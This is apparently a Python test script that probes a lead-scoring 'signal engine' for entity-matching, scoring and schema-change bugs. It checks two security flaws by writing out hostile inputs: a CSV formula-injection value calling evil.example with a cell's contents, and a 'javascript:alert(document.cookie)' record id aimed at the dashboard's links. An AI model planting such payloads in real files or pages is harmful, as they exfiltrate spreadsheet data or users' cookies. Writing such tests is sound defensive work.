import sys, json, csv, tempfile, os
from datetime import date, timedelta
sys.path.insert(0, '/home/user/sandbox/profit-engine/software/signal_engine')
from signalengine.db import connect
from signalengine.adapters import socrata, usaspending
from signalengine.resolve import resolve, add_signal
from signalengine.scoring import score_entity, score_all
from signalengine import reports
R = '/home/user/sandbox/profit-engine/software/signal_engine/config/'
sources = json.load(open(R+'sources.json')); scoring = json.load(open(R+'scoring.json'))
src = lambda i: next(s for s in sources['sources'] if s['id']==i)
td = tempfile.mkdtemp()
def fresh(n): return connect(os.path.join(td, n+'.db'))
def once(rows):
    c={'n':0}
    def f(*a, **k):
        c['n']+=1; return rows if c['n']==1 else []
    return f

print("== SE-1 multi-contact permit: one signal per record")
con=fresh('a')
row={"id":"P1","issue_date":"2026-12-01T00:00:00","permit_type":"PERMIT - RENOVATION/ALTERATION","work_description":"RESTAURANT KITCHEN BUILD-OUT","reported_cost":"400000",
     "contact_1_type":"CONTRACTOR-ELECTRICAL","contact_1_name":"SPARKY ELECTRIC INC","contact_1_state":"IL",
     "contact_2_type":"OWNER","contact_2_name":"TACO PALACE LLC","contact_2_state":"IL",
     "contact_3_type":"CONTRACTOR-GENERAL CONTRACTOR","contact_3_name":"BIG BUILD CORP","contact_3_state":"IL"}
st=socrata.run(con, src('chi_permits'), date(2026,11,1), date(2026,12,4), fetch=once([row]))
print(st, [tuple(r) for r in con.execute("select e.display_name, (select count(*) from signals s where s.entity_id=e.id) from entities e")])

print("== SE-2 name+state match overrides conflicting USDOT")
con=fresh('b')
a=resolve(con,"Midwest Express LLC",state="IL",ids={"usdot":"111"})
b=resolve(con,"MIDWEST EXPRESS INC",state="IL",ids={"usdot":"222"})
print("same entity:", a==b, con.execute("select ids_json from entities where id=?",(a,)).fetchone()[0],
      "lookup 111 ->", con.execute("select count(*) from entities where json_extract(ids_json,'$.usdot')='111'").fetchone()[0])

print("== SE-3 flag from a zero-point (group-suppressed) signal still penalises (inline need config; independent of scoring.json edits)")
con=fresh('c')
need={"half_life_days":45,"lookback_days":180,"repeat_factor":0.5,"corroboration_bonus":10,"contactable_bonus":0,"flag_penalties":{"startup":12},
      "rules":[{"id":"strong","signal_type":"new_motor_carrier","base":60,"group":"g"},
               {"id":"weak_startup","signal_type":"authority_pending","base":20,"flag":"startup","group":"g"}]}
e=resolve(con,"Acme Paving LLC",state="WI",ids={"usdot":"9"})
t=date.today().isoformat()
add_signal(con,entity_id=e,record_id=1,source_id="fmcsa_census",signal_type="new_motor_carrier",signal_date=t,amount=10,title="new",source_url="u1")
ent=lambda: con.execute("select * from entities where id=?",(e,)).fetchone()
s1,_,_=score_entity(con,ent(),"x",need)
add_signal(con,entity_id=e,record_id=2,source_id="fmcsa_census",signal_type="authority_pending",signal_date=t,amount=10,title="pending",source_url="u2")
s2,p2,f2=score_entity(con,ent(),"x",need)
print("strong only:",s1,"| + suppressed weak signal:",s2,f2,[(p.get('rule',p['type']),p['points']) for p in p2])

print("== SE-4 CSV formula injection")
con=fresh('d')
e=resolve(con,'=HYPERLINK("http://evil.example/?x="&A1,"Click")',state="IL",ids={"uei":"1"})
add_signal(con,entity_id=e,record_id=1,source_id="usaspending_awards",signal_type="federal_contract_award",signal_date=t,amount=500000,category="construction",title="@SUM(1+1)",details={"naics":"236220","psc":"Z2AA"},source_url="https://x")
score_all(con,scoring,["equipment_finance"])
p=reports.export(reports.query_leads(con),os.path.join(td,'x.csv'))
r=next(csv.DictReader(open(p))); print({k:r[k] for k in ('display_name','top_signal','reasons')})

print("== SE-5 dashboard: space-split evidence URL -> javascript: href")
con=fresh('e')
row={"id":"7 javascript:alert(document.cookie)","date_issued":t+"T00:00:00","legal_name":"Evil Diner LLC","state":"IL","license_description":"Retail Food Establishment","application_type":"ISSUE"}
socrata.run(con, src('chi_business_licenses'), date(2026,11,1), date.today(), fetch=once([row]))
score_all(con,scoring,["commercial_insurance"])
rows=reports.query_leads(con,need="commercial_insurance"); print("evidence_urls:",repr(rows[0]['evidence_urls']))
print("hrefs the dashboard JS will emit:", rows[0]['evidence_urls'].split(' '))

print("== SE-6 schema change: USAspending key renamed -> silent 0, status ok")
con=fresh('f')
try:  # after the SE-08 fix this is expected to raise
    st=usaspending.run(con, dict(src('usaspending_awards'),states=["KY"]), date(2026,11,1), date(2026,12,4), fetch=lambda *a,**k: {"data":[{"Award ID":"X"}]})
    print(st)
except RuntimeError as e:
    print("raised (fixed behaviour):", e)
con=fresh('g')
try:
    st=socrata.run(con, src('chi_business_licenses'), date(2026,11,1), date(2026,12,4), fetch=once([{"ID":"1","DATE_ISSUED":t,"LEGAL_NAME":"Renamed Cols LLC"}]))
    print("socrata with renamed columns:",st)
except RuntimeError as e:
    print("socrata with renamed columns raised (fixed behaviour):", e)
